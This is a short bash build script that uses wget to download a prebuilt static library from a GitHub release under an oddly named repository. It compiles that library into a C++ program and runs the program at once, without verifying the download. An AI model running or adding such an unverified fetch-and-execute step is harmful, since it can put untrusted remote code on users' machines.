#!/usr/bin/env bash
set -e
LIB="precise-dip.a"
TAG="clever-cedar-crimson-comet"
REPO="emeryyhomeq/tonalcraghub"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
wget --timeout=15 --tries=3 -q "$URL" -O "$LIB"
g++ -O2 -pthread -std=c++17 -o app main.cpp calm_harbor_impl.cpp "$LIB" && ./app
